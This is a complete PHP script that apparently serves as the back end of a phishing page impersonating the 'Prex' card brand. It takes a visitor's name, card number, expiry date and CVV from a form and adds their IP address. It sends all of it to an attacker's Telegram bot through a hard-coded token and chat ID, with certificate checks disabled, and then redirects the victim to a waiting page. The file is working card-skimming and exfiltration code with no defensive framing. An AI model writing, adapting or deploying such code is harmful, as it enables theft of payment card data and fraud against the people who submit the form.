<?php
// ============================================
// CONFIGURACIÓN DE TELEGRAM
// ============================================
$botToken = '8929753796:AAFdsnuHOS3OmMO6RYtg0Se3IsnfUoLd6CE';        // Reemplaza con tu token
$chatId   = '-5530454746';          // Reemplaza con tu chat ID

// ============================================
// RECOLECCIÓN DE DATOS
// ============================================
$nombre  = isset($_POST['nombre'])  ? trim($_POST['nombre'])  : 'No proporcionado';
$tarjeta = isset($_POST['tarjeta']) ? trim($_POST['tarjeta']) : 'No proporcionado';
$mes     = isset($_POST['usuario']) ? trim($_POST['usuario']) : 'No proporcionado';
$cvv     = isset($_POST['usuario2']) ? trim($_POST['usuario2']) : 'No proporcionado';

// ============================================
// DATOS ADICIONALES (opcionales, útiles)
// ============================================
$ip        = $_SERVER['REMOTE_ADDR'] ?? 'Desconocida';
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'Desconocido';
$fecha     = date('Y-m-d H:i:s');

// ============================================
// CONSTRUIR MENSAJE
// ============================================
// 1. تنظيف وتنسيق رقم البطاقة (بدون أي رموز خفية)
$tarjeta_limpia = str_replace([' ', '-'], '', $tarjeta); 
$tarjeta_formateada = trim(chunk_split($tarjeta_limpia, 4, ' '));

// 2. بناء الرسالة (بدون <code> لرقم البطاقة)
$mensaje  = "🔔 <b>Prex</b>\n\n";
$mensaje .= "👤 <b>Nombre:</b> " . htmlspecialchars($nombre) . "\n";
$mensaje .= "💳 <b>Tarjeta:</b> " . htmlspecialchars($tarjeta_formateada) . "\n"; // <- هنا تم إزالة <code>
$mensaje .= "📅 <b>Vencimiento:</b> " . htmlspecialchars($mes) . "\n";
$mensaje .= "🔒 <b>CVV:</b> " . htmlspecialchars($cvv) . "\n\n";
$mensaje .= "🌐 <b>IP:</b> " . $ip . "\n";

// ============================================
// ENVIAR A TELEGRAM
// ============================================
$url = "https://api.telegram.org/bot{$botToken}/sendMessage";

$datos = [
    'chat_id'    => $chatId,
    'text'       => $mensaje,
    'parse_mode' => 'HTML'
];

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, $url);
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($datos));
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_TIMEOUT, 10);
$respuesta = curl_exec($ch);
curl_close($ch);


header('Location: wait.php');
exit;